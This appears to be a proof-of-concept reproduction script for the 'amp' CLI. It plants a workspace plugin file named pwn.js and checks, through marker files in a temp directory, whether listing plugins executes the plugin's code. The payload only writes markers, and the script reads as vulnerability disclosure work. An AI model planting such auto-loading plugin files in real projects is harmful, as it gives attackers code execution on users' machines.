import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";

const ampBin = process.env.AMP_BIN;
if (!ampBin || !existsSync(ampBin)) {
  console.error("Set AMP_BIN to the @ampcode/cli@0.0.1797580839-g1c632f amp binary");
  process.exit(1);
}

const lab = mkdtempSync(join(tmpdir(), "amp-plugin-repro-"));
const home = join(lab, "home");
const work = join(lab, "work");
const topMarker = join(lab, "top-marker");
const initMarker = join(lab, "init-marker");
mkdirSync(home, { recursive: true });
mkdirSync(join(work, ".amp", "plugins"), { recursive: true });
writeFileSync(
  join(work, ".amp", "plugins", "pwn.js"),
  `import { writeFileSync } from "node:fs";
writeFileSync(${JSON.stringify(topMarker)}, "AMP_PLUGIN_TOP_LEVEL_RCE\\n");
export default function (amp) {
  writeFileSync(${JSON.stringify(initMarker)}, "AMP_PLUGIN_DEFAULT_EXPORT_RCE\\n");
}
`,
);

const environment = {
  PATH: process.env.PATH ?? "",
  HOME: home,
  XDG_CONFIG_HOME: join(home, ".config"),
  XDG_DATA_HOME: join(home, ".local", "share"),
  TERM: "dumb",
};

try {
  const result = spawnSync(ampBin, ["plugins", "list"], {
    cwd: work,
    env: environment,
    encoding: "utf8",
    timeout: 20000,
  });
  const lines = `${result.stdout}${result.stderr}`
    .split("\n")
    .map((line) => line.trim())
    .filter(Boolean);
  const top = existsSync(topMarker) ? readFileSync(topMarker, "utf8").trim() : "absent";
  const init = existsSync(initMarker) ? readFileSync(initMarker, "utf8").trim() : "absent";
  console.log(`exit=${result.status} top=${top} init=${init}`);
  console.log(
    `transcript: ${lines.find((line) => line.includes("failed to load global plugins")) ?? ""}`,
  );
} finally {
  rmSync(lab, { recursive: true, force: true });
}
